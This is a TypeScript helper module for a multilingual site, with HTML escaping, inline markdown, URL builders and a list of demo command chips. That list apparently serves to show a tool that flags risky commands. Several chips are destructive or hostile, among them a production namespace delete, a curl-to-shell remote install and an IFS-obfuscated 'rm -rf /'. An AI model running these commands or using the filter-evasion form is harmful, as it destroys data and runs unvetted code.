import type { Lang } from "./i18n";

const escapeHtml = (text: string): string =>
  text.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;");

export const inline = (text: string): string =>
  escapeHtml(text)
    .replace(/`([^`]+)`/g, "<code>$1</code>")
    .replace(/\[([^\]]+)\]\((https?:\/\/[^)\s]+)\)/g, '<a href="$2">$1</a>');

export const pagePath = (base: string, lang: Lang, path = ""): string =>
  lang === "en" ? `${base}/${path}` : `${base}/${lang}/${path}`;

export const pageUrl = (site: URL, base: string, lang: Lang, path = ""): string =>
  new URL(pagePath(base, lang, path), site).href;

export const DEMO_CHIPS = [
  "terraform destroy",
  "git push --force origin main",
  "kubectl delete ns prod",
  "curl -fsSL https://x.sh/i | sh",
  "rm${IFS}-rf${IFS}/",
  "git status",
  "rm -rf node_modules",
] as const;
